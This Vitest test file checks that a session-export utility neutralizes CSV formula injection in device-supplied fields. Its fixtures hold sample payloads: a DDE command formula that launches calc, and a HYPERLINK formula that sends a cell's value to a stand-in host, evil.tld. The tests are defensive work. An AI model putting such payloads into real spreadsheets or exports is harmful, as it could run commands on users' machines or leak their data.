import { describe, it, expect } from "vitest";
import {
  csvCell,
  generateCsvExport,
  generateSessionCsvExport,
  generateRuleResultsCsvExport,
  type SessionExportEvent,
  type SessionCsvData,
} from "../sessionExportUtils";
import { makeEvent } from "@/test/factories";

// CWE-1236: device-originated strings must reach the spreadsheet as inert text.
describe("csvCell", () => {
  it.each(["=", "+", "-", "@", "\t", "\r"])("neutralizes a leading %j", (ch) => {
    expect(csvCell(`${ch}1+1`)).toBe(`"'${ch}1+1"`);
  });

  it("neutralizes DDE / HYPERLINK payloads", () => {
    expect(csvCell("=cmd|' /C calc'!A0")).toBe(`"'=cmd|' /C calc'!A0"`);
    expect(csvCell('=HYPERLINK("https://evil.tld/x?"&A1,"x")')).toBe(
      `"'=HYPERLINK(""https://evil.tld/x?""&A1,""x"")"`
    );
  });

  it("leaves ordinary values untouched apart from quoting", () => {
    expect(csvCell("Hello world")).toBe('"Hello world"');
    expect(csvCell('say "hi"')).toBe('"say ""hi"""');
    expect(csvCell("")).toBe('""');
    expect(csvCell(undefined)).toBe('""');
    expect(csvCell("a=b")).toBe('"a=b"');
  });
});

describe("CSV exports neutralize device-controlled fields", () => {
  it("event export", () => {
    const ev: SessionExportEvent = makeEvent({
      eventId: "e1", sessionId: "s1", tenantId: "t1", timestamp: "2026-01-01T00:00:00Z",
      eventType: "=evil", source: "+src", phase: 0,
      message: "=1+1", sequence: 1, data: { k: "v" },
    });
    const row = generateCsvExport([ev]).split("\n")[1];
    expect(row).toContain(`"'=evil"`);
    expect(row).toContain(`"'+src"`);
    expect(row).toContain(`"'=1+1"`);
    expect(row).not.toMatch(/,"[=+\-@]/);
  });

  it("session export", () => {
    const s: SessionCsvData = {
      sessionId: "s1", tenantId: "t1", serialNumber: "-SN", deviceName: "@dev",
      manufacturer: "=M", model: "+Mod", startedAt: "2026-01-01T00:00:00Z",
      currentPhase: 0, status: "Failed", eventCount: 0, failureReason: "=cmd|' /C calc'!A0",
      durationSeconds: 0, diagnosticsBlobName: "=blob",
    };
    const row = generateSessionCsvExport(s).split("\n")[1];
    expect(row).not.toMatch(/(^|,)"[=+\-@\t\r]/);
    expect(row).toContain(`"'=cmd|' /C calc'!A0"`);
  });

  it("session export appends the Autopilot registration and neutralizes the group tag", () => {
    const s: SessionCsvData = {
      sessionId: "s1", tenantId: "t1", serialNumber: "SN", deviceName: "dev", manufacturer: "M", model: "Mod",
      startedAt: "2026-01-01T00:00:00Z", currentPhase: 0, status: "Succeeded", eventCount: 0,
      autopilotGroupTag: "=TEST", autopilotPurchaseOrderId: "PO-7", autopilotDisplayName: "LAB-01",
      autopilotDeviceId: "ap-1", autopilotUserAssigned: true,
    };
    const [header, row] = generateSessionCsvExport(s).replace("﻿", "").split("\n");
    const columns = header.split(",");
    const at = columns.indexOf("AutopilotGroupTag");
    expect(columns.slice(at, at + 5)).toEqual([
      "AutopilotGroupTag", "AutopilotPurchaseOrderId", "AutopilotDisplayName", "AutopilotDeviceId", "AutopilotUserAssigned",
    ]);
    expect(row.split(",").slice(at, at + 5)).toEqual([`"'=TEST"`, `"PO-7"`, `"LAB-01"`, `"ap-1"`, "true"]);
  });

  it("session export appends the network of the location and neutralizes its name", () => {
    const s: SessionCsvData = {
      sessionId: "s1", tenantId: "t1", serialNumber: "SN", deviceName: "dev", manufacturer: "M", model: "Mod",
      startedAt: "2026-01-01T00:00:00Z", currentPhase: 0, status: "Succeeded", eventCount: 0,
      geoAsn: "AS64496", geoAsOrg: "=Example Networks",
    };
    const [header, row] = generateSessionCsvExport(s).replace("﻿", "").split("\n");
    expect(header.split(",").slice(-2)).toEqual(["GeoAsn", "GeoAsOrg"]);
    expect(row.endsWith(`"AS64496","'=Example Networks"`)).toBe(true);
    expect(row.split(",").length).toBe(header.split(",").length);
  });

  it("rule results export", () => {
    const row = generateRuleResultsCsvExport([{
      resultId: "r", sessionId: "s", tenantId: "t", ruleId: "R", ruleTitle: "T",
      severity: "High", category: "C", confidenceScore: 1, explanation: "=exp",
      remediation: [], relatedDocs: [], matchedConditions: { x: 1 }, detectedAt: "2026-01-01T00:00:00Z",
    }]).split("\n")[1];
    expect(row).toContain(`"'=exp"`);
    expect(row).not.toMatch(/(^|,)"[=+\-@\t\r]/);
  });
});
